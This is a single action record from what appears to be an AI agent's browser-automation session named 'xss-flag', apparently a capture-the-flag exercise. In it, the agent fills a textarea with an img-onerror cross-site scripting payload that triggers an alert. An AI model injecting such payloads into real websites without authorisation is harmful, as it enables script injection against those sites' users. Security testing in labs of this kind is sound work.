# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fill textarea with img onerror payload which may not block in go-rod","directly_call_identifier":"fill_xss_img_onerror_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"fill","session":"xss-flag","target":"textarea[name=name]","timeout":10,"value":"\u003cimg src=x onerror=alert('XSS')\u003e"}}
```

